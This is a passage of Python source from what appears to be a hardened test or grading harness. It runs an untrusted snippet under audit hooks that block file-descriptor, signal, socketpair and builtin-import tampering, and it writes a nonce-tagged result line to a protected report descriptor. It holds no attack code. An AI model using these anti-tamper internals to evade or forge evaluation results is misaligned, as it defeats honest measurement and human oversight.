                    if _cur_c.co_qualname in _found:
                        raise RuntimeError(f"duplicate code qualname {_cur_c.co_qualname} in {_path}")
                    _found[_cur_c.co_qualname] = _bootstrap_code_fp(_cur_c)
                for _k in _cur_c.co_consts:
                    if type(_k) is _types.CodeType:
                        _q.append(_k)
            if set(_found) != set(_targets):
                raise RuntimeError(f"missing stdlib code targets in {_path}: {sorted(set(_targets) - set(_found))}")
            return _found

        _FP_SOCKET_SOCKETPAIR = _extract_stdlib_fps(STDLIB_SOCKET_REAL, ("socketpair",))["socketpair"]
        _runners_fps = _extract_stdlib_fps(STDLIB_ASYNCIO_RUNNERS_REAL, ("Runner.run", "Runner._on_sigint"))
        _FP_RUNNER_RUN = _runners_fps["Runner.run"]
        _FP_RUNNER_ON_SIGINT = _runners_fps["Runner._on_sigint"]
        _FP_BASE_EV_INIT = _extract_stdlib_fps(
            STDLIB_ASYNCIO_BASE_EVENTS_REAL,
            ("BaseEventLoop.__init__",),
        )["BaseEventLoop.__init__"]
        _sel_fps = _extract_stdlib_fps(
            STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL,
            ("BaseSelectorEventLoop._make_self_pipe", "BaseSelectorEventLoop.__init__"),
        )
        _FP_BASE_SEL_PIPE = _sel_fps["BaseSelectorEventLoop._make_self_pipe"]
        _FP_BASE_SEL_INIT = _sel_fps["BaseSelectorEventLoop.__init__"]
        _FP_UNIX_SEL_INIT = _extract_stdlib_fps(
            STDLIB_ASYNCIO_UNIX_EVENTS_REAL,
            ("_UnixSelectorEventLoop.__init__",),
        )["_UnixSelectorEventLoop.__init__"]

        _st0 = _raw_os_fstat(_report_fd)
        _report_ino = (_st0.st_dev, _st0.st_ino)
        _REPORT_FD_PATH_SUFFIX = f"/fd/{_report_fd}"

        def _collect_mod_codes(_mod, _allowed_mods):
            _codes = []
            _seen = set()

            def _walk_code(_c):
                _cid = id(_c)
                if _cid in _seen:
                    return
                _seen.add(_cid)
                _codes.append(_c)
                for _const in _c.co_consts:
                    if isinstance(_const, _types.CodeType):
                        _walk_code(_const)

            def _walk_obj(_o):
                _oid = id(_o)
                if _oid in _seen:
                    return
                _seen.add(_oid)
                if isinstance(_o, _types.CodeType):
                    _walk_code(_o)
                elif isinstance(_o, _types.FunctionType):
                    _walk_code(_o.__code__)
                elif isinstance(_o, (classmethod, staticmethod)):
                    _walk_obj(_o.__func__)
                elif isinstance(_o, property):
                    for _fn in (_o.fget, _o.fset, _o.fdel):
                        if _fn is not None:
                            _walk_obj(_fn)
                elif isinstance(_o, type) and getattr(_o, "__module__", None) in _allowed_mods:
                    for _v in _o.__dict__.values():
                        _walk_obj(_v)

            for _v in _mod.__dict__.values():
                _walk_obj(_v)
            return tuple(_codes)

        _fi_mod = _sys.modules["_frozen_importlib"]
        _fie_mod = _sys.modules["_frozen_importlib_external"]
        _fi_codes = _collect_mod_codes(_fi_mod, ("_frozen_importlib",))
        _fie_codes = _collect_mod_codes(_fie_mod, ("_frozen_importlib_external",))
        _CALL_WITH_FRAMES_REMOVED_ID = id(_fi_mod._call_with_frames_removed.__code__)
        _FIND_AND_LOAD_CODE_ID = id(_fi_mod._find_and_load.__code__)
        _COMPILE_BYTECODE_CODE_ID = id(_fie_mod._compile_bytecode.__code__)
        _FROZEN_IMPORTLIB_CODE_IDS = frozenset(id(c) for c in (_fi_codes + _fie_codes))
        _FROZEN_IMPORTLIB_EXT_CODE_IDS = frozenset(id(c) for c in _fie_codes)

        _SOURCE_FILE_LOADER_CLS = _fie_mod.SourceFileLoader
        _SOURCELESS_FILE_LOADER_CLS = _fie_mod.SourcelessFileLoader
        _EXTENSION_FILE_LOADER_CLS = _fie_mod.ExtensionFileLoader
        _FILE_FINDER_CLS = _fie_mod.FileFinder
        _FROZEN_IMPORTER_CLS = _fi_mod.FrozenImporter

        def _find_c_dict_get(_cls):
            for _b in _type_mro_get(_cls):
                _d = _type_dict_get(_b).get("__dict__")
                if type(_d) is _GetSetDescriptorType:
                    return _d.__get__
            raise RuntimeError(f"no C __dict__ descriptor on {_cls}")

        _FF_DICT_GET = _find_c_dict_get(_FILE_FINDER_CLS)
        _SFL_DICT_GET = _find_c_dict_get(_SOURCE_FILE_LOADER_CLS)
        _ALLOWED_FF_LOADERS = (
            _EXTENSION_FILE_LOADER_CLS,
            _SOURCE_FILE_LOADER_CLS,
            _SOURCELESS_FILE_LOADER_CLS,
        )
        _ALLOWED_FF_KEYS = frozenset({
            "path", "_loaders", "_path_mtime", "_path_cache", "_relaxed_path_cache",
        })
        _PINNED_LOADER_CLASSES = (
            _fie_mod.SourceFileLoader,
            _fie_mod.SourcelessFileLoader,
            _fie_mod.ExtensionFileLoader,
            _fie_mod.SourceLoader,
            _fie_mod.FileLoader,
            _fie_mod._LoaderBasics,
            _fie_mod.FileFinder,
            _fie_mod.PathFinder,
            _fi_mod.FrozenImporter,
            _fi_mod.BuiltinImporter,
        )
        _PINNED_LOADER_SPECS = tuple(
            (cls, cls.__bases__, tuple(sorted((k, id(v)) for k, v in cls.__dict__.items())))
            for cls in _PINNED_LOADER_CLASSES
        )
        _pinned_loader_vals = tuple(v for cls in _PINNED_LOADER_CLASSES for v in cls.__dict__.values())
        _LOADER_METHOD_CODE_IDS = frozenset(
            id(c)
            for cls in (
                _fie_mod.SourceFileLoader,
                _fie_mod.SourcelessFileLoader,
                _fie_mod.SourceLoader,
                _fie_mod.FileLoader,
                _fie_mod._LoaderBasics,
            )
            for c in _collect_mod_codes(cls, ("_frozen_importlib_external",))
        )
        _FROZEN_IMPORTER_CODE_IDS = frozenset(
            id(c) for c in _collect_mod_codes(_fi_mod.FrozenImporter, ("_frozen_importlib",))
        )
        _ORIG_FIE_IO_ID = id(_fie_mod._io)
        _ORIG_FILEIO_ID = id(_fie_mod._io.FileIO)

        _import_roots = []
        for _r in (
            STDLIB_REAL,
            REPO_REAL,
            _sys.prefix,
            _sys.base_prefix,
            _sys.exec_prefix,
            _sys.base_exec_prefix,
            *_sys.path,
        ):
            if _r and _os.path.isdir(_r):
                _rp = _os.path.realpath(_r)
                if _rp and _rp != "/":
                    if not _rp.endswith("/"):
                        _rp = _rp + "/"
                    if _rp not in _import_roots:
                        _import_roots.append(_rp)
        _ALLOWED_IMPORT_ROOT_PREFIXES = tuple(_import_roots)

        def _make_socketpair_stub(_audit=_raw_audit, _pe=PermissionError):
            def _socketpair_stub(*a, **kw):
                _out = []
                _audit("_harness.socketpair.call", a, kw, _out)
                if not _out:
                    raise _pe("audit-hook-blocked:socket.socketpair")
                _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _socketpair_stub

        _socketpair_stub = _make_socketpair_stub()

        def _make_signal_stub(_audit=_raw_audit, _pe=PermissionError):
            def _signal_stub(signalnum, handler):
                _out = []
                _audit("_harness.signal.call", signalnum, handler, _out)
                if not _out:
                    raise _pe("audit-hook-blocked:signal.signal")
                _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _signal_stub

        _signal_stub = _make_signal_stub()

        def _make_fix_co_filename_stub(_audit=_raw_audit, _pe=PermissionError):
            def _fix_co_filename_stub(code, path):
                _out = []
                _audit("_harness.imp.fix_co_filename", code, path, _out)
                if not _out:
                    raise _pe(f"audit-hook-blocked:_imp._fix_co_filename:{path}")
                _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _fix_co_filename_stub

        _fix_co_filename_stub = _make_fix_co_filename_stub()

        def _make_os_dup_stub(_audit=_raw_audit, _pe=PermissionError):
            def _os_dup_stub(fd, /):
                _out = []
                _audit("_harness.os.dup", fd, _out)
                if not _out:
                    raise _pe("audit-hook-blocked:os.dup.report_fd")
                _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _os_dup_stub

        def _make_os_dup2_stub(_audit=_raw_audit, _pe=PermissionError):
            def _os_dup2_stub(fd, fd2, inheritable=True):
                _out = []
                _audit("_harness.os.dup2", fd, fd2, inheritable, _out)
                if not _out:
                    raise _pe("audit-hook-blocked:os.dup2.report_fd")
                _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _os_dup2_stub

        def _make_os_close_stub(_audit=_raw_audit, _pe=PermissionError):
            def _os_close_stub(fd):
                _out = []
                _audit("_harness.os.close", fd, _out)
                if not _out:
                    raise _pe("audit-hook-blocked:os.close.report_fd")
                _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _os_close_stub

        def _make_os_closerange_stub(_audit=_raw_audit, _pe=PermissionError):
            def _os_closerange_stub(fd_low, fd_high, /):
                _out = []
                _audit("_harness.os.closerange", fd_low, fd_high, _out)
                if not _out:
                    raise _pe("audit-hook-blocked:os.closerange.report_fd")
                _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _os_closerange_stub

        _os_dup_stub = _make_os_dup_stub()
        _os_dup2_stub = _make_os_dup2_stub()
        _os_close_stub = _make_os_close_stub()
        _os_closerange_stub = _make_os_closerange_stub()

        _imp_mod = _sys.modules.get("_imp")
        _orig_fix_co_filename = None
        _sealed_imp = None
        if _imp_mod is not None:
            _sealed_imp = _types.ModuleType("_imp")
            for _safe_imp_attr in (
                "source_hash",
                "extension_suffixes",
                "is_builtin",
                "is_frozen",
                "is_frozen_package",
                "check_hash_based_pycs",
                "lock_held",
                "pyc_magic_number_token",
                "_override_multi_interp_extensions_check",
            ):
                if hasattr(_imp_mod, _safe_imp_attr):
                    setattr(_sealed_imp, _safe_imp_attr, getattr(_imp_mod, _safe_imp_attr))

            def _blocked_create_builtin(spec, *, _audit=_raw_audit, _pe=PermissionError):
                name = getattr(spec, "name", "")
                _audit("_imp.create_builtin", name)
                raise _pe(f"audit-hook-blocked:_imp.create_builtin:{name}")

            def _blocked_exec_builtin(mod, *, _audit=_raw_audit, _pe=PermissionError):
                name = getattr(mod, "__name__", "")
                _audit("_imp.exec_builtin", name)
                raise _pe(f"audit-hook-blocked:_imp.exec_builtin:{name}")

            def _blocked_init_frozen(name, *, _audit=_raw_audit, _pe=PermissionError):
                _audit("_imp.init_frozen", name)
                raise _pe(f"audit-hook-blocked:_imp.init_frozen:{name}")

            _imp_mod.create_builtin = _blocked_create_builtin
            if hasattr(_imp_mod, "exec_builtin"):
                _imp_mod.exec_builtin = _blocked_exec_builtin
            if hasattr(_imp_mod, "init_frozen"):
                _imp_mod.init_frozen = _blocked_init_frozen
            if hasattr(_imp_mod, "_fix_co_filename"):
                _orig_fix_co_filename = _imp_mod._fix_co_filename
                _imp_mod._fix_co_filename = _fix_co_filename_stub
            _sys.modules.pop("_imp", None)

        _SEAL_FINDER, _SEAL_FINDER_CLS, _finder_codes, _exec_codes, _run_pop_exec_code = _build_seal_finder(
            _ModuleSpec,
            _types,
            _sys,
            _sealed_imp,
            _raw_audit,
            _socketpair_stub,
            _builtins,
            _orig_build_class,
            _dict_items,
            _mod_dict_get,
        )
        _RUN_POP_EXEC_CODE_ID = id(_run_pop_exec_code)
        _ORIG_SEAL_CLS_ID = id(_SEAL_FINDER_CLS)
        _ORIG_SEAL_BASES = _SEAL_FINDER_CLS.__bases__
        _ORIG_SEAL_CLS_DICT = tuple(sorted((k, id(v)) for k, v in _SEAL_FINDER_CLS.__dict__.items()))
        _seal_cls_vals = tuple(_SEAL_FINDER_CLS.__dict__.values())

        _snippet_main = _types.ModuleType("__main__")
        _snippet_code = compile(_snippet_src, "<audit-snippet>", "exec")
        _nonce_bytes = _audit_nonce.encode("ascii")

        _keepalive_refs = (
            _SEAL_FINDER,
            _SEAL_FINDER_CLS,
            _seal_cls_vals,
            _PINNED_LOADER_CLASSES,
            _pinned_loader_vals,
            _sys.meta_path,
            _finder_codes,
            _exec_codes,
            _fi_codes,
            _fie_codes,
            _top_mod_code,
            _socketpair_stub.__code__,
            _signal_stub.__code__,
            _fix_co_filename_stub.__code__,
            _os_dup_stub.__code__,
            _os_dup2_stub.__code__,
            _os_close_stub.__code__,
            _os_closerange_stub.__code__,
            _install_harness.__code__,
            _build_seal_finder.__code__,
        )

        # Unprivileged exit context: holds ZERO _nonce_bytes, ZERO _os_write, ZERO _os_exit, ZERO _report_fd.
        # Phase 0 formats exception text via pure C (never invoking user __str__/__repr__) and latches it
        # into _dispatch_hook BEFORE any user atexit or thread cleanup runs.
        class _HarnessContext:
            __slots__ = ()

            def __enter__(self, *, _code=_snippet_code, _ns=_snippet_main.__dict__):
                return _code, _ns

            def __exit__(
                self,
                exc_type,
                exc_val,
                _tb,
                *,
                _audit=_raw_audit,
                _atexit_run=_atexit_run,
                _t_enum=_threading_enumerate,
                _t_main=_threading_main,
                _Thread_join=_Thread_join,
                _Thread_daemon=_Thread_daemon,
                _gc_isenabled=_gc_isenabled,
                _gc_disable=_gc_disable,
                _gc_enable=_gc_enable,
                _type=type,
                _str=str,
                _bytes=bytes,
                _int=int,
                _bool=bool,
                _tuple=tuple,
                _len=len,
                _int_str=int.__str__,
                _type_name_get=_type_name_get,
                _BaseException=BaseException,
                _BaseException_args_get=BaseException.args.__get__,
                _keepalive=_keepalive_refs,
            ):
                _was_gc = _gc_isenabled()
                if _was_gc:
                    _gc_disable()
                try:
                    if exc_type is None:
                        _err_hex = b""
                    else:
                        _ename = _type_name_get(exc_type) if _type(exc_type) is _type else "Exception"
                        if _type(_ename) is not _str:
                            _ename = "Exception"
                        try:
                            _raw_args = _BaseException_args_get(exc_val)
                        except _BaseException:
                            _raw_args = ()
                        if _type(_raw_args) is _tuple and _len(_raw_args) > 0:
                            _parts = []
                            for _a in _raw_args:
                                _at = _type(_a)
                                if _at is _str:
                                    _parts.append(_a)
                                elif _at is _bytes:
                                    _parts.append(_a.decode("utf-8", "replace"))
                                elif _at is _bool:
                                    _parts.append("True" if _a else "False")
                                elif _at is _int:
                                    _parts.append(_int_str(_a))
                                elif _a is None:
                                    _parts.append("None")
                                else:
                                    _an = _type_name_get(_at) if _type(_at) is _type else "object"
                                    _parts.append(f"<{_an if _type(_an) is _str else 'object'}>")
                            _msg = _parts[0] if _len(_parts) == 1 else ("(" + ", ".join(_parts) + ")")
                            _emsg = f"{_ename}: {_msg}" if _msg else _ename
                        else:
                            _emsg = _ename
                        _err_hex = _emsg.encode("utf-8", "replace")[:2048].hex().encode("ascii")
                    _audit("_harness.exit.record_exc", _err_hex)
                finally:
                    if _was_gc:
                        _gc_enable()

                # Phase 1: Flush atexit callbacks and join non-daemon threads with zero exit secrets on stack.
                try:
                    _main_t = _t_main()
                    for _t in _t_enum():
                        if _t is not _main_t and not _Thread_daemon(_t):
                            _Thread_join(_t, timeout=5.0)
                except _BaseException:
                    pass
                try:
                    _atexit_run()
                except _BaseException:
                    pass
                try:
                    _main_t = _t_main()
                    for _t in _t_enum():
                        if _t is not _main_t and not _Thread_daemon(_t):
                            _Thread_join(_t, timeout=5.0)
                except _BaseException:
                    pass

                # Phase 2: Leaf C-only END marker writer inside _dispatch_hook.
                _was_gc2 = _gc_isenabled()
                if _was_gc2:
                    _gc_disable()
                try:
                    _audit("_harness.exit.finish")
                finally:
                    if _was_gc2:
                        _gc_enable()
                return True

        _HARNESS_EXIT_CODE_ID = id(_HarnessContext.__exit__.__code__)
        _HARNESS_CODE_IDS = frozenset(
            id(c)
            for c in (
                _install_harness.__code__,
                _build_seal_finder.__code__,
                _socketpair_stub.__code__,
                _signal_stub.__code__,
                _fix_co_filename_stub.__code__,
                _os_dup_stub.__code__,
                _os_dup2_stub.__code__,
                _os_close_stub.__code__,
                _os_closerange_stub.__code__,
                *_finder_codes,
                _HarnessContext.__enter__.__code__,
                _HarnessContext.__exit__.__code__,
            )
        )
        _POP_EXEC_CODE_IDS = tuple((id(c), name) for c, name in _exec_codes)
        _sys.meta_path.insert(0, _SEAL_FINDER)
        _ORIG_META_PATH_ID = id(_sys.meta_path)
        _ORIG_META_PATH_IDS = tuple(id(_x) for _x in _sys.meta_path)
        _ORIG_PATH_HOOKS_ID = id(_sys.path_hooks)
        _ORIG_PATH_HOOKS_IDS = tuple(id(_x) for _x in _sys.path_hooks)
        _ORIG_PATH_IMPORTER_CACHE_ID = id(_sys.path_importer_cache)
        _SEAL_FINDER_ID = id(_SEAL_FINDER)
        _meta_path_keepalive = tuple(_sys.meta_path)
        _path_hooks_keepalive = tuple(_sys.path_hooks)

        class _OnceSlot:
            __slots__ = (
                "_fn", "_af_unix", "_sock_stream", "_exc_hex", "_finished",
                "_sock_mod", "_sock_sp_code", "_af_cls", "_sk_cls",
                "_runners_dict", "_runner_cls", "_runner_run_code", "_runner_on_sigint_fn",
                "_abs_ev_cls", "_base_ev_cls",
                "_sel_dict", "_base_sel_cls", "_sel_pipe_code", "_sel_init_code", "_sel_inst_dict_desc",
                "_unix_sel_cls", "_unix_inst_dict_desc",
            )

            def __init__(self):
                for _sn in self.__slots__:
                    object.__setattr__(self, _sn, None)

            def __setattr__(self, name, value):
                if object.__getattribute__(self, name) is not None:
                    raise AttributeError("write-once slot")
                object.__setattr__(self, name, value)

            def __delattr__(self, name):
                raise AttributeError("read-only slot")

        _priv_slot = _OnceSlot()
        _Signals_cls = _signal_mod.Signals
        _SIGINT_VAL = int(_signal_mod.SIGINT)
        _signal_c_mod = _sys.modules.get("_signal")
        _orig_signal = getattr(_signal_c_mod, "signal", None) if _signal_c_mod is not None else None

        # Hook #0: zero-secret cyclic-GC disabler registered before _dispatch_hook/_audit_hook
        # so even Python 3.12 RESUME-time GC triggers can never enter a callback with hook secrets on stack.
        def _gc_pre(event, args, *, _gc_disable=_gc_disable):
            _gc_disable()

        # Hook #1: private non-raising C-only dispatcher holding raw C callables, _nonce_bytes, and
        # _priv_slot exclusively in CPython's C audit-hook list. ZERO FunctionType/list/set/dict in
        # kwdefaults or closures; NEVER raises; NEVER invokes user dunder protocols or descriptors.
        def _dispatch_hook(
            event,
            args,
            *,
            _sys=_sys,
            _builtins_mod=_builtins,
            _orig_build_class=_orig_build_class,
            _sha256=_sha256,
            _signal_mod=_signal_mod,
            _FIE_MOD=_fie_mod,
            _report_fd=_report_fd,
            _report_ino=_report_ino,
            _nonce_bytes=_nonce_bytes,
            _gc_isenabled=_gc_isenabled,
            _gc_disable=_gc_disable,
            _gc_enable=_gc_enable,
            _os_fstat=_raw_os_fstat,
            _os_stat=_raw_os_stat,
            _os_lstat=_raw_os_lstat,
            _os_readlink=_raw_os_readlink,
            _os_getcwd=_raw_os_getcwd,
            _os_write=_raw_os_write,
            _os_exit=_raw_os_exit,
            _id=id,
            _type=type,
            _object=object,
            _str=str,
            _bytes=bytes,
            _int=int,
            _bool=bool,
            _float=float,
            _complex=complex,
            _Ellipsis=Ellipsis,
            _int_eq=int.__eq__,
            _int_str=int.__str__,
            _float_hex=float.hex,
            _Signals_cls=_Signals_cls,
            _EnumType=_EnumType,
            _partial_cls=_partial_cls,
            _default_int_handler=_default_int_handler,
            _CodeType=_types.CodeType,
            _FunctionType=_types.FunctionType,
            _CellType=_CellType,
            _MethodType=_types.MethodType,
            _ModuleType=_types.ModuleType,
            _BuiltinFunctionType=_types.BuiltinFunctionType,
            _GetSetDescriptorType=_GetSetDescriptorType,
            _getset_get=_getset_get,
            _list=list,
            _tuple=tuple,
            _dict=dict,
            _len=len,
            _range=range,
            _OSError=OSError,
            _ValueError=ValueError,
            _S_IFMT=0o170000,
            _S_IFLNK=0o120000,
            _S_IFREG=0o100000,
            _dict_values=dict.values,
            _dict_items=_dict_items,
            _mp_items=_mp_items,
            _flp_items=_flp_items,
            _type_dict_get=_type_dict_get,
            _type_name_get=_type_name_get,
            _type_mro_get=_type_mro_get,
            _type_bases_get=_type_bases_get,
            _mod_dict_get=_mod_dict_get,
            _func_code_get=_func_code_get,
            _func_globals_get=_func_globals_get,
            _func_closure_get=_func_closure_get,
            _cell_contents_get=_cell_contents_get,
            _method_self_get=_method_self_get,
            _method_func_get=_method_func_get,
            _partial_func_get=_partial_func_get,
            _FF_DICT_GET=_FF_DICT_GET,
            _SFL_DICT_GET=_SFL_DICT_GET,
            _BaseException=BaseException,
            _StopIter=StopIteration,
            _RUN_POP_EXEC_CODE_ID=_RUN_POP_EXEC_CODE_ID,
            _HARNESS_EXIT_CODE_ID=_HARNESS_EXIT_CODE_ID,
            _TOP_MODULE_CODE_ID=_TOP_MODULE_CODE_ID,
            _CALL_WITH_FRAMES_REMOVED_ID=_CALL_WITH_FRAMES_REMOVED_ID,
            _FIND_AND_LOAD_CODE_ID=_FIND_AND_LOAD_CODE_ID,
            _COMPILE_BYTECODE_CODE_ID=_COMPILE_BYTECODE_CODE_ID,
            _FROZEN_IMPORTLIB_CODE_IDS=_FROZEN_IMPORTLIB_CODE_IDS,
            _HARNESS_CODE_IDS=_HARNESS_CODE_IDS,
            _LOADER_METHOD_CODE_IDS=_LOADER_METHOD_CODE_IDS,
            _FROZEN_IMPORTER_CODE_IDS=_FROZEN_IMPORTER_CODE_IDS,
            _SOURCE_FILE_LOADER_CLS=_SOURCE_FILE_LOADER_CLS,
            _FROZEN_IMPORTER_CLS=_FROZEN_IMPORTER_CLS,
            _PINNED_LOADER_SPECS=_PINNED_LOADER_SPECS,
            _ORIG_FIE_IO_ID=_ORIG_FIE_IO_ID,
            _ORIG_FILEIO_ID=_ORIG_FILEIO_ID,
            _ALLOWED_IMPORT_ROOT_PREFIXES=_ALLOWED_IMPORT_ROOT_PREFIXES,
            _ORIG_META_PATH_ID=_ORIG_META_PATH_ID,
            _ORIG_META_PATH_IDS=_ORIG_META_PATH_IDS,
            _ORIG_PATH_HOOKS_ID=_ORIG_PATH_HOOKS_ID,
            _ORIG_PATH_HOOKS_IDS=_ORIG_PATH_HOOKS_IDS,
            _ORIG_PATH_IMPORTER_CACHE_ID=_ORIG_PATH_IMPORTER_CACHE_ID,
            _SEAL_FINDER_ID=_SEAL_FINDER_ID,
            _ORIG_SEAL_CLS_ID=_ORIG_SEAL_CLS_ID,
            _ORIG_SEAL_BASES=_ORIG_SEAL_BASES,
            _ORIG_SEAL_CLS_DICT=_ORIG_SEAL_CLS_DICT,
            _FILE_FINDER_CLS=_FILE_FINDER_CLS,
            _ALLOWED_FF_LOADERS=_ALLOWED_FF_LOADERS,
            _ALLOWED_FF_KEYS=_ALLOWED_FF_KEYS,
            _FIX_CO_STUB_ID=id(_fix_co_filename_stub.__code__),
            _SIGNAL_STUB_ID=id(_signal_stub.__code__),
            _SOCKETPAIR_STUB_ID=id(_socketpair_stub.__code__),
            _OS_DUP_STUB_ID=id(_os_dup_stub.__code__),
            _OS_DUP2_STUB_ID=id(_os_dup2_stub.__code__),
            _OS_CLOSE_STUB_ID=id(_os_close_stub.__code__),
            _OS_CLOSERANGE_STUB_ID=id(_os_closerange_stub.__code__),
            _SIGINT_VAL=_SIGINT_VAL,
            _STDLIB_SIGNAL_REAL=STDLIB_SIGNAL_REAL,
            _STDLIB_ASYNCIO_RUNNERS_REAL=STDLIB_ASYNCIO_RUNNERS_REAL,
            _STDLIB_SOCKET_REAL=STDLIB_SOCKET_REAL,
            _STDLIB_ASYNCIO_EVENTS_REAL=STDLIB_ASYNCIO_EVENTS_REAL,
            _STDLIB_ASYNCIO_BASE_EVENTS_REAL=STDLIB_ASYNCIO_BASE_EVENTS_REAL,
            _STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL=STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL,
            _STDLIB_ASYNCIO_UNIX_EVENTS_REAL=STDLIB_ASYNCIO_UNIX_EVENTS_REAL,
            _FP_SOCKET_SOCKETPAIR=_FP_SOCKET_SOCKETPAIR,
            _FP_RUNNER_RUN=_FP_RUNNER_RUN,
            _FP_RUNNER_ON_SIGINT=_FP_RUNNER_ON_SIGINT,
            _FP_BASE_EV_INIT=_FP_BASE_EV_INIT,
            _FP_BASE_SEL_PIPE=_FP_BASE_SEL_PIPE,
            _FP_BASE_SEL_INIT=_FP_BASE_SEL_INIT,
            _FP_UNIX_SEL_INIT=_FP_UNIX_SEL_INIT,
            _orig_fix_co_filename=_orig_fix_co_filename,
            _orig_signal=_orig_signal,
            _orig_os_dup=_orig_os_dup,
            _orig_os_dup2=_orig_os_dup2,
            _orig_os_close=_orig_os_close,
            _orig_os_closerange=_orig_os_closerange,
            _priv_slot=_priv_slot,
        ):
            _was_gc = _gc_isenabled()
            if _was_gc:
                _gc_disable()
            try:
                if _type(event) is not _str or _type(args) is not _tuple or not event.startswith("_harness."):
                    return
                if event == "_harness.exit.record_exc":
                    if _len(args) == 1 and _type(args[0]) is _bytes and _priv_slot._exc_hex is None:
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if (
                            _f is not None
                            and _id(_f.f_code) == _HARNESS_EXIT_CODE_ID
                            and _f.f_back is not None
                            and _id(_f.f_back.f_code) == _TOP_MODULE_CODE_ID
                            and _f.f_back.f_back is None
                        ):
                            _priv_slot._exc_hex = args[0]
                    return
                if event == "_harness.exit.finish":
                    if _len(args) == 0 and _priv_slot._finished is None and _priv_slot._exc_hex is not None:
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if (
                            _f is not None
                            and _id(_f.f_code) == _HARNESS_EXIT_CODE_ID
                            and _f.f_back is not None
                            and _id(_f.f_back.f_code) == _TOP_MODULE_CODE_ID
                            and _f.f_back.f_back is None
                        ):
                            _priv_slot._finished = True
                            _end_line = b"E:" + _nonce_bytes + b":" + _priv_slot._exc_hex + b"\\n"
                            try:
                                _st = _os_fstat(_report_fd)
                                if (_st.st_dev, _st.st_ino) != _report_ino:
                                    _os_exit(99)
                                _off = 0
                                while _off < _len(_end_line):
                                    _n = _os_write(_report_fd, _end_line[_off:])
                                    if _n <= 0:
                                        _os_exit(99)
                                    _off += _n
                            except _BaseException:
                                _os_exit(99)
                    return
                if event == "_harness.socketpair.register":
                    if _len(args) == 0 and _priv_slot._fn is None:
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                            _e = None
                        if _f is not None and _id(_f.f_code) == _RUN_POP_EXEC_CODE_ID:
                            _mod = None
                            for _k, _v in _flp_items(_f.f_locals):
                                if _type(_k) is _str and _k == "module":
                                    _mod = _v
                                    break
                            if _type(_mod) is _ModuleType:
                                _md = _mod_dict_get(_mod)
                                if _type(_md) is _dict:
                                    _mname = _sp = _af = _ss = None
                                    for _k, _v in _dict_items(_md):
                                        if _type(_k) is _str:
                                            if _k == "__name__":
                                                _mname = _v
                                            elif _k == "socketpair":
                                                _sp = _v
                                            elif _k == "AF_UNIX":
                                                _af = _v
                                            elif _k == "SOCK_STREAM":
                                                _ss = _v
                                    if (
                                        _type(_mname) is _str
                                        and _mname == "_socket"
                                        and _type(_sp) is _BuiltinFunctionType
                                        and _type(_af) is _int
                                        and _type(_ss) is _int
                                    ):
                                        _priv_slot._fn = _sp
                                        _priv_slot._af_unix = _af
                                        _priv_slot._sock_stream = _ss
                    return
                if event == "_harness.stdlib.register":
                    if _len(args) != 1 or _type(args[0]) is not _str:
                        return
                    _reg_name = args[0]
                    if _reg_name not in (
                        "socket",
                        "asyncio.runners",
                        "asyncio.events",
                        "asyncio.base_events",
                        "asyncio.selector_events",
                        "asyncio.unix_events",
                    ):
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                        _e = None
                    if _f is None or _id(_f.f_code) != _RUN_POP_EXEC_CODE_ID:
                        return
                    _cur_bc = None
                    for _k, _v in _dict_items(_mod_dict_get(_builtins_mod)):
                        if _type(_k) is _str and _k == "__build_class__":
                            _cur_bc = _v
                            break
                    if _cur_bc is not _orig_build_class:
                        return
                    _mod = None
                    for _k, _v in _flp_items(_f.f_locals):
                        if _type(_k) is _str and _k == "module":
                            _mod = _v
                            break
                    if _type(_mod) is not _ModuleType:
                        return
                    _md = _mod_dict_get(_mod)
                    if _type(_md) is not _dict:
                        return
                    _mname = _mfile = None
                    for _k, _v in _dict_items(_md):
                        if _type(_k) is _str:
                            if _k == "__name__":
                                _mname = _v
                            elif _k == "__file__":
                                _mfile = _v
                    if _type(_mname) is not _str or _mname != _reg_name or _type(_mfile) is not _str or not _mfile:
                        return
                    _rp_p = _mfile if _mfile.startswith("/") else (_os_getcwd() + "/" + _mfile)
                    _rp_q = _tuple(_rp_p.split("/"))
                    _rp_acc = ()
                    _rp_hops = 0
                    while _rp_q:
                        _rp_c = _rp_q[0]
                        _rp_q = _rp_q[1:]
                        if not _rp_c or _rp_c == ".":
                            continue
                        if _rp_c == "..":
                            if _rp_acc:
                                _rp_acc = _rp_acc[:-1]
                            continue
                        _rp_cand = "/" + "/".join(_rp_acc + (_rp_c,))
                        try:
                            _rp_st = _os_lstat(_rp_cand)
                        except _OSError:
                            _rp_acc = _rp_acc + (_rp_c,)
                            continue
                        if (_rp_st.st_mode & _S_IFMT) == _S_IFLNK:
                            _rp_hops += 1
                            if _rp_hops > 64:
                                _rp_acc = _rp_acc + (_rp_c,)
                                continue
                            try:
                                _rp_lnk = _os_readlink(_rp_cand)
                            except _OSError:
                                _rp_acc = _rp_acc + (_rp_c,)
                                continue
                            if _rp_lnk.startswith("/"):
                                _rp_acc = ()
                            _rp_q = _tuple(_rp_lnk.split("/")) + _rp_q
                            continue
                        _rp_acc = _rp_acc + (_rp_c,)
                    _mfile_real = "/" + "/".join(_rp_acc)
                    _fn_checks = ()
                    if _reg_name == "socket":
                        if _priv_slot._sock_mod is not None or _mfile_real != _STDLIB_SOCKET_REAL:
                            return
                        _sp_fn = _af_c = _sk_c = None
                        for _k, _v in _dict_items(_md):
                            if _type(_k) is _str:
                                if _k == "socketpair":
                                    _sp_fn = _v
                                elif _k == "AddressFamily":
                                    _af_c = _v
                                elif _k == "SocketKind":
                                    _sk_c = _v
